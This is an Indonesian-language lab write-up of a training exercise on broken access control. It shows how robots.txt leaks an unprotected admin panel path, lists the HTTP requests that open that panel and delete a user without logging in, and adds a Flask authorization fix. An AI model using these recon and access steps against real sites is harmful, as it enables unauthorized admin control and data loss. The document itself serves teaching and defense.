# Unprotected admin functionality

**Topik:** Access control | **Level:** Apprentice | **Tanggal:** 2026-12-29

## Celahnya apa

Broken access control (unprotected admin panel). Aplikasi menyembunyikan halaman admin tanpa menerapkan pengecekan autentikasi maupun otorisasi di sisi server, lalu secara tidak sengaja membocorkan path halaman tersebut lewat file `robots.txt`.

## Petunjuk awal

- Tidak ada link ke panel admin di halaman utama atau navigasi.
- Mengakses file standar seperti `/robots.txt` menampilkan direktif `Disallow: /administrator-panel` yang seharusnya tidak diketahui publik.

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | Akses `/admin` atau cek menu navigasi situs | Tidak ditemukan link admin. |
| 2 | Akses `GET /robots.txt` | `200 OK`, berisi `Disallow: /administrator-panel`. |
| 3 | Akses `GET /administrator-panel` langsung tanpa login | `200 OK`, panel admin terbuka dan menampilkan daftar user. |
| 4 | Klik **Delete** pada user `carlos` (`GET /administrator-panel/delete?username=carlos`) | User `carlos` terhapus dan lab selesai. |

## Payload yang berhasil

```http
GET /robots.txt HTTP/1.1
```

Lalu akses path yang ditemukan:

```http
GET /administrator-panel HTTP/1.1
GET /administrator-panel/delete?username=carlos HTTP/1.1
```

## Kenapa berhasil

Aplikasi hanya mengandalkan *security by obscurity* — menganggap pengguna biasa tidak akan tahu URL panel admin karena tidak ditautkan di UI. Di sisi server, endpoint `/administrator-panel` dan aksi `/administrator-panel/delete` tidak memeriksa apakah pengguna sudah login dan memiliki role admin.

Selain itu, mencantumkan path sensitif di `robots.txt` justru memberi petunjuk langsung ke attacker karena file tersebut bersifat publik dan memang dibaca oleh siapa saja, bukan mekanisme keamanan.

## Dampak di dunia nyata

- **Pengambilalihan fungsi administratif:** siapa pun tanpa akun atau hak akses bisa mengakses dashboard admin.
- **Manipulasi & kehilangan data:** attacker dapat menghapus user lain, mengubah role, melihat data sensitif, atau mengubah konfigurasi aplikasi.
- Bisa membuka celah lebih lanjut ke pengambilalihan akun penuh atau kompromi sistem.

## Cara mencegah

1. **Terapkan authorization check di server** pada setiap endpoint sensitif (termasuk sub-route seperti `/administrator-panel/delete`), jangan hanya menyembunyikan URL atau tombol di UI.
2. **Jangan taruh path sensitif di `robots.txt`** jika memang tidak ingin mudah dienumerasi (walaupun inti perlindungannya tetap pada access control server).
3. **Gunakan middleware otorisasi terpusat** dengan prinsip *deny by default*, serta gunakan method HTTP yang sesuai (misalnya `POST`/`DELETE` + CSRF protection) untuk aksi yang mengubah data.

```python
from functools import wraps
from flask import abort, session


def require_admin(view_func):
    @wraps(view_func)
    def wrapper(*args, **kwargs):
        if not session.get("user_id"):
            abort(401)  # Belum login
        if session.get("role") != "admin":
            abort(403)  # Bukan admin
        return view_func(*args, **kwargs)

    return wrapper


@app.route("/administrator-panel")
@require_admin
def admin_panel():
    ...


@app.route("/administrator-panel/delete", methods=["POST"])
@require_admin
def delete_user():
    ...
```

## Pelajaran

- **Hal baru yang kupelajari:** Menyembunyikan URL admin bukan kontrol keamanan (*security by obscurity*), dan `robots.txt` justru sering menjadi titik awal recon untuk menemukan endpoint sensitif.
- **Yang akan kucek lebih dulu lain kali:** Saat menguji access control, selalu cek `/robots.txt`, `/sitemap.xml`, file JS/HTML yang memuat route tersembunyi, lalu uji apakah endpoint sensitif tetap bisa diakses tanpa sesi/role yang seharusnya.
